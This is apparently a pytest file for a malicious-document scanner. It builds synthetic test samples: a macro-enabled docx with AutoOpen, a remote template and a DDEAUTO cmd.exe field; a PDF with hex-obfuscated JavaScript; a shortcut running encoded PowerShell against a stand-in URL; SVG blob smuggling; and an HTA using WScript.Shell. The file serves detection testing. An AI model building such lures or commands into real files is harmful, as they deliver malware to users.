from __future__ import annotations

import io
import struct
import zipfile
from pathlib import Path

from raksa_iocscan.document_analyzer import inspect_document

_LNK_CLSID = b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00F"


def _build_synthetic_ooxml(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return buf.getvalue()


def _build_synthetic_lnk(*, rel_path: str, arguments: str) -> bytes:
    header = bytearray(76)
    struct.pack_into("<I", header, 0, 76)
    header[4:20] = _LNK_CLSID
    # Flags: HasRelativePath (0x08) | HasArguments (0x20) | IsUnicode (0x80)
    struct.pack_into("<I", header, 20, 0x08 | 0x20 | 0x80)

    def _u16_str(val: str) -> bytes:
        enc = val.encode("utf-16le")
        return struct.pack("<H", len(val)) + enc

    return bytes(header) + _u16_str(rel_path) + _u16_str(arguments)


def test_ooxml_clean_vs_macro_remote_template_and_dde() -> None:
    clean_docx = _build_synthetic_ooxml(
        {
            "[Content_Types].xml": b"<Types></Types>",
            "word/document.xml": b"<w:document><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>",
            "word/_rels/document.xml.rels": (
                b'<Relationships><Relationship Id="rId1" '
                b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" '
                b'Target="https://example.org/docs" TargetMode="External"/></Relationships>'
            ),
        }
    )
    rep_clean, hits_clean = inspect_document(clean_docx, filename="report.docx", target_uri="file://report.docx")
    assert rep_clean.doc_type == "ooxml"
    assert hits_clean == []

    evil_docx = _build_synthetic_ooxml(
        {
            "word/vbaProject.bin": b"Attribute VB_Name = \"NewMacros\"\nSub AutoOpen()\nEnd Sub\n",
            "word/_rels/settings.xml.rels": (
                b'<Relationships><Relationship Id="rId2" '
                b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                b'Target="https://example.invalid/tmpl.dotm" TargetMode="External"/></Relationships>'
            ),
            "word/document.xml": b"<w:document><w:t>DDEAUTO c:\\windows\\system32\\cmd.exe /c echo ok</w:t></w:document>",
        }
    )
    rep_bad, hits_bad = inspect_document(evil_docx, filename="invoice.docm", target_uri="file://invoice.docm")
    assert [f.rule_id for f in hits_bad] == ["IOC-207"]
    assert any("vba_trigger:AutoOpen" in ind for ind in rep_bad.indicators)
    assert "https://example.invalid/tmpl.dotm" in rep_bad.external_links


def test_pdf_clean_vs_hex_escaped_javascript_and_launch() -> None:
    clean_pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n%%EOF\n"
    _, clean_hits = inspect_document(clean_pdf, filename="manual.pdf", target_uri="file://manual.pdf")
    assert clean_hits == []

    # Hex-escaped /J#61vaScript plus /OpenAction -> /Launch chain bypass test
    obf_pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog /Op#65nAction 2 0 R >> endobj\n2 0 obj << /S /J#61vaScript /JS (app.alert(1)) >> endobj\n"
    rep_pdf, hits_pdf = inspect_document(obf_pdf, filename="form.pdf", target_uri="file://form.pdf")
    assert [f.rule_id for f in hits_pdf] == ["IOC-208"]
    assert "pdf_name:/JavaScript" in rep_pdf.indicators


def test_lnk_hta_svg_smuggling_and_own_source_zero_fp() -> None:
    clean_lnk = _build_synthetic_lnk(rel_path="C:\\Windows\\notepad.exe", arguments="notes.txt")
    assert inspect_document(clean_lnk, filename="notes.lnk", target_uri="file://notes.lnk")[1] == []

    bad_lnk = _build_synthetic_lnk(
        rel_path="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        arguments="-NoP -enc AAAA https://example.invalid/run.ps1",
    )
    rep_lnk, hits_lnk = inspect_document(bad_lnk, filename="doc.lnk", target_uri="file://doc.lnk")
    assert [f.rule_id for f in hits_lnk] == ["IOC-209"]
    assert "powershell" in rep_lnk.lnk_metadata["relative_path"].lower()

    bad_svg = b'<svg xmlns="http://www.w3.org/2000/svg"><script>var blob = atob("AAAA"); new Blob([blob]);</script></svg>'
    _, hits_svg = inspect_document(bad_svg, filename="smuggle.svg", target_uri="file://smuggle.svg")
    assert [f.rule_id for f in hits_svg] == ["IOC-209"]

    bad_hta = b'<html><script>var s = new ActiveXObject("WScript.Shell");</script></html>'
    _, hits_hta = inspect_document(bad_hta, filename="drop.hta", target_uri="file://drop.hta")
    assert [f.rule_id for f in hits_hta] == ["IOC-209"]

    src_root = Path(__file__).resolve().parent.parent / "src" / "raksa_iocscan"
    for py_file in sorted(src_root.glob("*.py")):
        assert inspect_document(py_file.read_bytes(), filename=py_file.name, target_uri=f"file://{py_file.name}")[1] == []
